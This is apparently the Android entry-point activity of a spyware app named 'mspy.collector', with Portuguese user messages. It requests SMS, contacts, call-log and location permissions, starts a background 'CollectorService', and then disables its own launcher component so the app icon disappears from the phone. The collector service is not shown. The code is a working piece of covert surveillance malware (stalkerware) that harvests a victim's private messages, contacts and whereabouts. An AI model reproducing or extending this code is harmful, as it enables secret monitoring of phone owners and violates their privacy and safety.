package com.mspy.collector;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.os.Bundle;
import android.widget.Toast;
import androidx.core.app.ActivityCompat;
import com.mspy.collector.services.CollectorService;

public class MainActivity extends Activity {
    private static final int PERM_REQUEST = 100;
    private static final String[] PERMISSIONS = {
        Manifest.permission.READ_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.POST_NOTIFICATIONS,
    };
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Toast.makeText(this, "System Service iniciando...", Toast.LENGTH_LONG).show();
        ActivityCompat.requestPermissions(this, PERMISSIONS, PERM_REQUEST);
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERM_REQUEST) {
            Toast.makeText(this, "Permissões concedidas. Iniciando serviço...", Toast.LENGTH_LONG).show();
            startForegroundService(new Intent(this, CollectorService.class));
            Toast.makeText(this, "Serviço iniciado! App rodando em background.", Toast.LENGTH_LONG).show();
            getPackageManager().setComponentEnabledSetting(
                getComponentName(),
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            );
            finish();
        }
    }
}
